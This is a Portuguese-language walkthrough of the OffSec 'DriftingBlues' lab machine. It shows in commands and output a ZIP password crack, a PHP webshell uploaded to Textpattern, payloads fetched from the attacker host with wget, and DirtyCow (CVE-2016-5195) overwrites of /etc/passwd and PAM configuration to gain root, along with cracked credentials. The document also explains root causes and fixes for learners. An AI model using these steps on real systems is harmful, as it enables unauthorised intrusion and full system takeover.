---
tags: [pentest, ctf, writeup, "offsec", "textpattern", "dirtycow"]
alvo: "192.168.240.219"
hostname: "driftingblues"
plataforma: "OffSec"
servico: "Textpattern CMS 4.8.3"
cve: "CVE-2016-5195 (DirtyCow)"
nivel: "Easy"
status: "rooted"
data: "2026-08-18"
atacante_ip: "192.168.45.183"
---

# Walkthrough — DriftingBlues (192.168.240.219)

---

## Índice

- [Visão geral da cadeia](#visão-geral-da-cadeia)
- [Como pensar neste alvo](#como-pensar-neste-alvo)
- [Conceitos para iniciante total](#conceitos-para-iniciante-total)
- [Pré-requisitos](#pré-requisitos)
- [Fase 1 — Reconhecimento](#fase-1--reconhecimento)
- [Fase 2 — Enumeração Web/Serviço](#fase-2--enumeração-webserviço)
- [Fase 3 — Exploração / Foothold](#fase-3--exploração--foothold)
- [Fase 4 — Pós-exploração](#fase-4--pós-exploração)
- [Fase 5 — Escalação de Privilégios](#fase-5--escalação-de-privilégios)
- [Troubleshooting real](#troubleshooting-real)
- [Causa-raiz e correção](#causa-raiz-e-correção)
- [Glossário](#glossário)
- [Checklist final](#checklist-final)
- [Cadeia de exploração resumida](#cadeia-de-exploração-resumida)

---

## Visão geral da cadeia

```
Recon (nmap) → 80/http
  → robots.txt hint ("add .zip to dir-brute") → /spammer.zip
    → zip2john + john (rockyou) → senha: myspace4 → creds.txt → mayer:lionheart
      → Login Textpattern CMS 4.8.3 → upload webshell PHP → RCE como www-data
        → Kernel 3.2.0-4-amd64 (DirtyCow / CVE-2016-5195)
          → DirtyCow #1: /etc/passwd → root sem senha
          → DirtyCow #2: /etc/pam.d/common-auth → nullok_secure → nullok
          → DirtyCow #3: /etc/passwd → shell corrigido (/bin/bash)
            → Python2 pty.fork() + su root (senha vazia) → root
```

**Resumo executivo:** a máquina tem um único serviço HTTP expondo um site estático simples. O `robots.txt` fornece um hint sobre extensão `.zip`, levando a `/spammer.zip` — um arquivo protegido com senha que contém as credenciais do Textpattern CMS. Após login, o upload autenticado de arquivo PHP entrega RCE como `www-data`. A escalação de privilégio explora o kernel 3.2.0 (vulnerável a DirtyCow) por meio de três passos encadeados: zerar a senha do root no `/etc/passwd`, contornar a restrição `nullok_secure` do PAM em `/etc/pam.d/common-auth`, e executar `su root` através de um PTY criado em Python2.

---

## Como pensar neste alvo

- **Observação inicial:** `nmap` revela apenas a porta 80 (HTTP). A homepage é um site institucional estático simples.
- **Pista imediata:** `robots.txt` não apenas lista diretórios proibidos mas também fornece um hint direto: *"dont forget to add .zip extension to your dir-brute"* — sinal para incluir `.zip` na enumeração.
- **Pergunta ofensiva:** "qual arquivo `.zip` está disponível neste servidor e o que ele contém?"
- **Teste → resultado:** wordlist customizada com nomes comuns de backup testada com extensão `.zip` → `/spammer.zip` (200 OK). Arquivo ZIP protegido com senha, crackeável com `john` + `rockyou` → `myspace4` → `creds.txt` com `mayer:lionheart`.
- **Hipótese de privesc:** `uname -r` retorna `3.2.0-4-amd64` — kernel extremamente antigo, vulnerável a DirtyCow (CVE-2016-5195). Não há usuário intermediário (verificado via `cat /etc/passwd` e `ls /home/` — ambos sem conta de usuário com shell interativo além de root).
- **Bloqueio real:** o DirtyCow padrão (FireFart e variantes) escreve o conteúdo via `argv[2]`, que ao ser passado via substituição de comando `$(...)` tem a `\n` final removida → shell no `/etc/passwd` fica `/bin/bashh`. Além disso, `nullok_secure` no PAM bloqueia senhas vazias em PTYs. Esses dois problemas foram resolvidos com variantes modificadas do exploit.

---

## Conceitos para iniciante total

### robots.txt como vetor de inteligência

- **O que é:** arquivo de texto na raiz do site que instrui crawlers/bots sobre quais URLs não indexar. É público e qualquer usuário pode lê-lo via `curl http://alvo/robots.txt`.
- **Por que importa para pentest:** administradores frequentemente listam em `Disallow:` exatamente os caminhos mais sensíveis. Aqui o arquivo foi além e embutiu um hint explícito sobre a extensão `.zip`.
- **Analogia:** é como um cartaz de "Não entre aqui" — quem coloca o cartaz inadvertidamente também revela onde está a porta.

### Arquivo ZIP protegido com senha → John the Ripper

- **O que é:** ZIP pode criptografar seu conteúdo com uma senha. `zip2john` extrai o hash da senha do ZIP em formato entendido pelo John the Ripper. `john` então realiza um ataque de dicionário contra esse hash.
- **Por que o ataque funciona:** senhas fracas (como `myspace4`, encontrada no `rockyou.txt`) são testadas em milissegundos.
- **Analogia:** o ZIP é um cofre com combinação. `zip2john` tira uma foto da fechadura; `john` testa combinações conhecidas até abrir.

### DirtyCow (CVE-2016-5195) — Escrita em arquivo read-only via race condition

- **O que é:** falha no mecanismo de Copy-on-Write (COW) do kernel Linux que permite a um processo não-privilegiado escrever em páginas de memória mapeadas como somente-leitura, efetivamente modificando arquivos que só root poderia alterar — como `/etc/passwd`.
- **Como funciona:** dois threads correm em paralelo: um chama `madvise(MADV_DONTNEED)` repetidamente para descartar a cópia privada do mapeamento, o outro escreve via `/proc/self/mem` no endereço mapeado. Na janela de tempo entre o descarte e a recriação da cópia privada, o write vai para a página original — o arquivo real.
- **Por que afeta este kernel:** Linux 3.2.0 é anterior ao patch de outubro de 2016 (backportado para Debian em 3.2.84+).
- **Analogia:** é como rabiscar em um livro da biblioteca enquanto o segurança está distraído olhando para outro lado. Normalmente a caneta não escreve em livros lacrados, mas no momento exato em que o lacre é renovado, a caneta passa.

### nullok vs nullok_secure no PAM

- **O que é:** `pam_unix.so` com opção `nullok` permite autenticação com senha vazia. `nullok_secure` faz o mesmo, mas **apenas de terminais listados em `/etc/securetty`** — que tipicamente inclui só consoles físicos (`tty1`–`tty6`) e portas seriais, não pseudo-terminais (`pty`).
- **Impacto:** mesmo com root sem senha no `/etc/passwd`, `su root` de dentro de um PTY criado por Python `pty.fork()` é **rejeitado** com `nullok_secure`. Mudando para `nullok`, qualquer PTY funciona.
- **Por que podemos mudar o PAM:** porque DirtyCow permite escrever em qualquer arquivo de sistema, incluindo `/etc/pam.d/common-auth`.

---

## Pré-requisitos

| Item | Valor / Comando de verificação |
|---|---|
| IP do alvo | `192.168.240.219` |
| IP do atacante (tun0) | `ip addr show tun0 \| grep "inet "` → `192.168.45.183` |
| Hostname | `driftingblues` |
| Ferramentas usadas | `nmap`, `curl`, `zip2john`, `john`, `feroxbuster`, `gcc`, `python` (2.x) |
| Wordlists | `/usr/share/wordlists/rockyou.txt`, lista customizada de nomes comuns |
| Exploit compilado no alvo | `dirty_file.c` — variante de DirtyCow que lê o conteúdo de substituição de um arquivo (não de `argv[2]`), evitando problemas de stripping de newline |

---

## Fase 1 — Reconhecimento

### Etapa 1 — Descoberta de portas

**Hipótese/Objetivo:** identificar a superfície de ataque.

```bash
nmap -p- --open -T5 --min-rate=5000 -Pn -n 192.168.240.219
```

| Flag | O que faz | Por que aqui |
|---|---|---|
| `-p-` | Varre todas as 65535 portas | Não perder serviço em porta alta |
| `--open` | Mostra só portas abertas | Reduz ruído |
| `-T5 --min-rate=5000` | Timing agressivo | Lab controlado, prioriza velocidade |
| `-Pn` | Pula ping | Host pode bloquear ICMP |
| `-n` | Sem resolução DNS | Evita atraso |

**Saída obtida:**

```
PORT   STATE SERVICE
80/tcp open  http
```

**O que observar:** apenas HTTP — superfície mínima.

**Decisão tomada:** scan detalhado na porta 80 e enumeração web.

### Etapa 2 — Versões e scripts

```bash
nmap -p80 -sC -sV -oN /tmp/nmap_detail.txt 192.168.240.219
```

**Saída obtida:**

```
PORT   STATE SERVICE VERSION
80/tcp open  http    Apache/2.2.22 (Debian)
|_http-title: driftingblues
```

**O que observar:** Apache 2.2.22 em Debian — versão bastante antiga. Sem indicação de CMS na saída do nmap.

---

## Fase 2 — Enumeração Web/Serviço

**Hipótese/Objetivo:** identificar a aplicação real e a superfície de ataque.

### Cabeçalhos e fingerprint

```bash
curl -sI http://192.168.240.219/ | grep -iE "server|x-powered|location|set-cookie"
whatweb http://192.168.240.219/
```

**Saída obtida:** Apache/2.2.22, página estática simples com título "driftingblues". Sem CMS identificado na raiz.

### Checagem de arquivos padrão

```bash
curl -s http://192.168.240.219/robots.txt
```

**Saída obtida:**

```
User-agent: *
Disallow: /textpattern/textpattern

dont forget to add .zip extension to your dir-brute
;)
```

**O que observar:** dois achados críticos em um único arquivo:
1. `/textpattern/textpattern` disallow → confirma que há um Textpattern CMS instalado em `/textpattern/`
2. Hint explícito sobre extensão `.zip` → procurar arquivo zip acessível

### Enumeração da versão do Textpattern

```bash
curl -s http://192.168.240.219/textpattern/README.txt | head -3
```

**Saída obtida:**

```
Textpattern CMS 4.8.3
Released under the GNU General Public License.
```

**Decisão tomada:** antes de feroxbuster, seguir o hint do robots.txt e buscar o arquivo `.zip`.

### Busca pelo arquivo ZIP

Testando nomes comuns de backup com extensão `.zip`:

```bash
for name in backup admin drifting blues driftingblues spammer secret hidden; do
  CODE=$(curl -so /dev/null -w "%{http_code}" http://192.168.240.219/$name.zip)
  [ "$CODE" = "200" ] && echo "FOUND: $name.zip"
done
```

**Saída obtida:**

```
FOUND: spammer.zip
```

---

## Fase 3 — Exploração / Foothold

### Obtendo as credenciais

**Download do arquivo:**

```bash
curl http://192.168.240.219/spammer.zip -o /tmp/spammer.zip
unzip /tmp/spammer.zip   # pede senha
```

Arquivo protegido com senha. Crack com John the Ripper:

```bash
zip2john /tmp/spammer.zip > /tmp/spammer.hash
john /tmp/spammer.hash --wordlist=/usr/share/wordlists/rockyou.txt
```

**Saída obtida:**

```
myspace4         (spammer.zip/creds.txt)
```

**Extração:**

```bash
unzip -P myspace4 /tmp/spammer.zip -d /tmp/spammer/
cat /tmp/spammer/creds.txt
```

```
mayer:lionheart
```

### Login no Textpattern e upload do webshell

**Login:**

```bash
# Obter token de sessão
TOKEN=$(curl -s http://192.168.240.219/textpattern/textpattern/index.php -c /tmp/txp.txt \
  | grep -oP '"_txp_uid":"[^"]*"' | cut -d'"' -f4)

# Autenticar
curl -s -c /tmp/txp.txt -b /tmp/txp.txt \
  -d "p_userid=mayer&p_password=lionheart&_txp_uid=${TOKEN}&txp_login=Log+in&event=login" \
  "http://192.168.240.219/textpattern/textpattern/index.php" -L | grep -q "logout" && echo "OK"
```

**Upload do webshell via Files:**

```bash
# Obter token de upload
UPLOAD_TOKEN=$(curl -s -b /tmp/txp.txt \
  "http://192.168.240.219/textpattern/textpattern/index.php?event=file" \
  | grep -oP '"_txp_token":"[^"]*"' | cut -d'"' -f4)

# Upload
echo '<?php system($_GET["cmd"]); ?>' > /tmp/sh.php

curl -s -b /tmp/txp.txt \
  -F "event=file" -F "step=file_insert" \
  -F "_txp_token=$UPLOAD_TOKEN" \
  -F "thefile=@/tmp/sh.php;type=application/octet-stream" \
  -F "name=sh.php" \
  "http://192.168.240.219/textpattern/textpattern/index.php"
```

**Confirmação de RCE:**

```bash
curl -s "http://192.168.240.219/textpattern/files/sh.php?cmd=id"
```

```
uid=33(www-data) gid=33(www-data) groups=33(www-data)
```

**Wrapper para comandos:**

```bash
webcmd() { curl -s -G "http://192.168.240.219/textpattern/files/sh.php" --data-urlencode "cmd=$1"; }
```

---

## Fase 4 — Pós-exploração

**Reconhecimento imediato (via webshell):**

```bash
webcmd "id && whoami && uname -r"
webcmd "cat /etc/passwd | grep -v nologin | grep -v false"
webcmd "ls /home/"
webcmd "sudo -l 2>&1"
```

**Saída obtida:**

```
uid=33(www-data) gid=33(www-data) groups=33(www-data)
www-data
3.2.0-4-amd64

root:x:0:0:root:/root:/bin/bash
mysql:x:102:105:MySQL Server,,,:/nonexistent:/bin/false

(diretório /home vazio)

sudo: no tty present and no askpass program specified
```

**O que observar:**
- Kernel `3.2.0-4-amd64` — extremamente antigo, vulnerável a DirtyCow
- Sem usuário intermediário (apenas `root` com shell real; `/home` vazio)
- Sem `sudo` utilizável diretamente como `www-data`
- Flag de usuário: **não existe** (`/home` vazio, nenhum `local.txt` acessível como `www-data`)

**Credenciais do banco de dados** (encontradas em config da aplicação):

```bash
webcmd "cat /var/www/textpattern/textpattern/config.php"
```

```
$txpcfg['user'] = 'drifter';
$txpcfg['pass'] = 'imjustdrifting31';
$txpcfg['db']   = 'textpattern_db';
```

> Credenciais de banco testadas para acesso MySQL (sem `FILE` privilege) e login Textpattern — não úteis diretamente para privesc. Registradas para reuso de senha, caso necessário.

---

## Fase 5 — Escalação de Privilégios

> **Kernel 3.2.0-4-amd64 → CVE-2016-5195 (DirtyCow)**
>
> Permite escrever em arquivos de sistema somente-leitura via race condition no mecanismo de Copy-on-Write do kernel.

### Problema 1 — Variante padrão falha (write_len=0 / shell corrompido)

A variante FireFart do DirtyCow passa o conteúdo via `argv[2]`, que ao ser expandido por `$(printf "...\n")` **perde a `\n` final** (command substitution strip trailing newlines). Resultado: o shell no `/etc/passwd` fica `/bin/bashh` em vez de `/bin/bash`.

**Solução: `dirty_file.c`** — variante que lê o conteúdo de substituição diretamente de um arquivo, eliminando o problema de quoting e newline stripping.

```c
// dirty_file.c — lê replacement de argv[2] como caminho de arquivo
int main(int argc, char *argv[]) {
    // argv[1] = arquivo alvo (ex: /etc/passwd)
    // argv[2] = arquivo com o novo conteúdo
    int cf = open(argv[2], O_RDONLY);
    struct stat cs; fstat(cf, &cs);
    char *new_content = malloc(cs.st_size);
    new_len = read(cf, new_content, cs.st_size);
    // ... race condition threads idênticos ao DirtyCow padrão
}
```

### Problema 2 — PAM bloqueia senha vazia em PTY (`nullok_secure`)

`/etc/pam.d/common-auth` contém:

```
auth  [success=1 default=ignore]  pam_unix.so nullok_secure
```

`nullok_secure` só permite autenticação com senha vazia a partir de terminais listados em `/etc/securetty` (consoles físicos). Um PTY criado via `python pty.fork()` **não é aceito**.

**Solução:** usar DirtyCow para sobrescrever `/etc/pam.d/common-auth` trocando `nullok_secure` por `nullok       ` (7 espaços para manter o mesmo tamanho de arquivo de 1221 bytes).

---

### Passo a passo da escalação

#### 1. Compilar `dirty_file` no alvo

```bash
# Servir os arquivos no atacante
cd /tmp/dc && python3 -m http.server 8000 &

# No alvo (via webshell)
webcmd "wget -q http://192.168.45.183:8000/dirty_file.c -O /tmp/dirty_file.c"
webcmd "gcc -pthread /tmp/dirty_file.c -o /tmp/dirty_file && echo OK"
```

#### 2. DirtyCow #1 — Zerar senha do root em `/etc/passwd`

A linha original tem 32 bytes (`root:x:0:0:root:/root:/bin/bash\n`). A substituição deve ter 31 bytes (`root::0:0:root:/root:/bin/bash\n`) para que o char `\n` na posição 30 sobrescreva o `h` original — deixando o `\n` original na posição 31 intacto (double newline inofensivo).

**Cuidado:** usar `printf > arquivo` (não `$(...)`), pois redirecionamento preserva o `\n` final:

```bash
# No alvo
webcmd "printf 'root::0:0:root:/root:/bin/bash\n' > /tmp/new_passwd_line"
webcmd "wc -c /tmp/new_passwd_line"   # deve ser 31
webcmd "nohup /tmp/dirty_file /etc/passwd /tmp/new_passwd_line > /tmp/cow1.log 2>&1 &"
```

Polling até `head -1 /etc/passwd` mostrar `root::0:0:root:/root:/bin/bash` (sem o duplo `h`).

#### 3. DirtyCow #2 — Contornar `nullok_secure` em `/etc/pam.d/common-auth`

```bash
# No atacante: criar versão modificada (mesmo tamanho de 1221 bytes)
sed 's/nullok_secure/nullok       /' /tmp/dc/common-auth.orig > /tmp/dc/common-auth.patched
wc -c /tmp/dc/common-auth.patched   # deve ser 1221

# No alvo
webcmd "wget -q http://192.168.45.183:8000/common-auth.patched -O /tmp/common-auth.patched"
webcmd "nohup /tmp/dirty_file /etc/pam.d/common-auth /tmp/common-auth.patched > /tmp/cow2.log 2>&1 &"
```

Polling até `grep nullok /etc/pam.d/common-auth` mostrar apenas `nullok` (sem `_secure`).

#### 4. Shell root via Python2 `pty.fork()`

Com root sem senha e PAM aceitando PTYs, criar um PTY real via Python2 e executar `su root`:

```python
# su_pty.py (Python 2)
import os, pty, time

pid, fd = pty.fork()
if pid == 0:
    os.execvp("su", ["su", "-s", "/bin/bash", "root", "-c",
        "id > /tmp/r.txt; cat /root/proof.txt >> /tmp/r.txt; chmod 644 /tmp/r.txt"])
else:
    time.sleep(0.5)
    try: os.read(fd, 4096)   # consumir prompt "Password:"
    except: pass
    os.write(fd, b"\n")      # enviar senha vazia (Enter)
    time.sleep(2)
    os.waitpid(pid, 0)
```

```bash
webcmd "wget -q http://192.168.45.183:8000/su_pty.py -O /tmp/su_pty.py && python /tmp/su_pty.py"
webcmd "cat /tmp/r.txt"
```

**Saída obtida:**

```
uid=0(root) gid=0(root) groups=0(root)
8c1e34c86488944b9d1cfb2ef2732a31
```

**Root flag:** `8c1e34c86488944b9d1cfb2ef2732a31`

---

## Troubleshooting real

| Sintoma | Causa | Solução |
|---|---|---|
| Shell do root no `/etc/passwd` ficou `/bin/bashh` (duplo `h`) | `$(printf "...\n")` via command substitution strip a `\n` final → DirtyCow escreveu 30 bytes, deixando o `h` original na posição 30 intacto | Usar `printf "..." > arquivo` (redirecionamento preserva `\n`) + `dirty_file.c` que lê o replacement de um arquivo |
| `dirty_file.c` compilado com write_len=0 (variante anterior) | Conteúdo passado via variável de shell com single quotes dentro de `nohup sh -c '...$VAR...'` — `$VAR` não expande dentro de single quotes | Mudar para `dirty_file.c` que abre `argv[2]` como path de arquivo com `open()` + `read()` |
| `su root` falha: "Authentication failure" mesmo com senha vazia | `nullok_secure` no PAM rejeita autenticação passwordless em pseudo-terminais (pty) | DirtyCow em `/etc/pam.d/common-auth`: trocar `nullok_secure` por `nullok       ` (mesmo tamanho) |
| `su: must be run from a terminal` via webshell simples | Webshell PHP roda sem TTY alocado; `su` requer terminal controlador | Usar `python pty.fork()` para criar PTY real no alvo antes de chamar `su` |
| "Cannot execute /bin/bashh" no su mesmo com `-s /bin/bash` | Versão de `su` no Debian 6 usa o shell do `/etc/passwd` e ignora `-s` quando o campo está preenchido | Corrigir o shell no `/etc/passwd` para `/bin/bash` usando DirtyCow com o replacement de 31 bytes correto |
| Exploit FireFart completa (imprime "Complete line") mas não modifica o arquivo | Race condition não está sendo vencida; ou o exploit usa fork + write via O_RDONLY (mecanismo diferente do /proc/self/mem) | Trocar para variante `/proc/self/mem` (threads madvise + procselfmem) que é mais confiável |
| VPN cai durante a exploração (target unreachable) | Sessão VPN instável / IP do alvo mudou após reset | Verificar `ip addr show tun0`; confirmar nova rota com `ip route get <alvo>` |

---

## Causa-raiz e correção

| Vulnerabilidade | Causa-raiz | Correção |
|---|---|---|
| Credenciais em arquivo ZIP público (`/spammer.zip`) | Arquivo com credenciais deixado acessível na raiz do web server | Remover arquivos sensíveis do DocumentRoot; nunca armazenar credenciais em texto plano em locais públicos |
| Login Textpattern com credencial fraca | Senha `lionheart` utilizável por força bruta com wordlist comum | Política de senha forte; autenticação multifator; limitar tentativas de login |
| Upload de arquivo PHP autenticado via Textpattern Files | Textpattern 4.8.3 permite upload de arquivos `.php` via Files sem validação de extensão bloqueadora | Atualizar Textpattern; configurar Apache para não executar PHP em diretório de uploads; validar extensão/MIME server-side |
| Escrita em arquivos de sistema (CVE-2016-5195 / DirtyCow) | Kernel Linux 3.2.0 — vulnerável a race condition no mecanismo COW do `mmap` | Atualizar kernel para versão com patch do DirtyCow (≥3.2.84 no Debian Wheezy) |

---

## Glossário

- **CVE-2016-5195 (DirtyCow)** — vulnerabilidade de race condition no kernel Linux que permite escrita em páginas de memória mapeadas como somente-leitura (arquivos de sistema).
- **Copy-on-Write (COW)** — mecanismo do kernel que cria uma cópia privada de uma página de memória ao ser modificada; DirtyCow explora a janela de tempo durante esse processo.
- **`/proc/self/mem`** — arquivo especial do kernel que representa o espaço de endereçamento do processo atual; permite escrever diretamente em endereços de memória, incluindo mapeamentos de arquivos.
- **`madvise(MADV_DONTNEED)`** — syscall que descarta a cópia privada de uma página mapeada, fazendo o kernel buscar o conteúdo original novamente — usada como o "outro lado" da race condition no DirtyCow.
- **nullok / nullok_secure** — opções do módulo `pam_unix.so`: `nullok` permite senhas vazias de qualquer terminal; `nullok_secure` só de terminais listados em `/etc/securetty`.
- **`pty.fork()` (Python)** — cria um pseudo-terminal (PTY) real e faz fork do processo; o filho tem o PTY como terminal controlador, satisfazendo programas como `su` que exigem TTY.
- **RCE** — Remote Code Execution; execução de código arbitrário no servidor.
- **Command substitution** — sintaxe `$(comando)` em shell que substitui pelo output do comando, **stripping trailing newlines** — comportamento que causa o bug do `/bin/bashh`.

---

## Checklist final

- [x] Portas: `nmap -p-` completo antes do scan detalhado
- [x] `robots.txt` checado imediatamente após curl -sI
- [x] Hint do `robots.txt` seguido antes de rodar feroxbuster genérico
- [x] Arquivo ZIP crackeado com `john` + rockyou
- [x] Versão do CMS identificada via README antes de qualquer scan de diretório
- [x] Vetor de upload confirmado (Textpattern Files) antes de tentar exploit genérico
- [x] `uname -r` rodado imediatamente pós-shell → decisão de vetor (DirtyCow)
- [x] Tamanho exato do arquivo validado antes de cada operação DirtyCow (`wc -c`)
- [x] Flags localizadas por `find`, conteúdo lido (não confiar apenas no nome)
- [x] PAM config verificada (`/etc/pam.d/common-auth`) antes de tentar `su` com senha vazia

---

## Cadeia de exploração resumida

```
nmap -p- (porta 80) → nmap -p80 -sC -sV (Apache 2.2.22)
  → curl robots.txt → hint ".zip" + Disallow: /textpattern
    → Textpattern 4.8.3 (README.txt)
      → busca /spammer.zip → zip2john + john → myspace4
        → creds.txt: mayer:lionheart
          → login Textpattern → upload sh.php → RCE www-data
            → uname -r: 3.2.0-4-amd64 → DirtyCow (CVE-2016-5195)
              → dirty_file.c compilado no alvo
                → DirtyCow #1: /etc/passwd → root sem senha (31 bytes com \n)
                  → DirtyCow #2: /etc/pam.d/common-auth → nullok_secure → nullok (1221 bytes)
                    → Python2 pty.fork() + su root + Enter → root
                      → proof.txt: 8c1e34c86488944b9d1cfb2ef2732a31
```
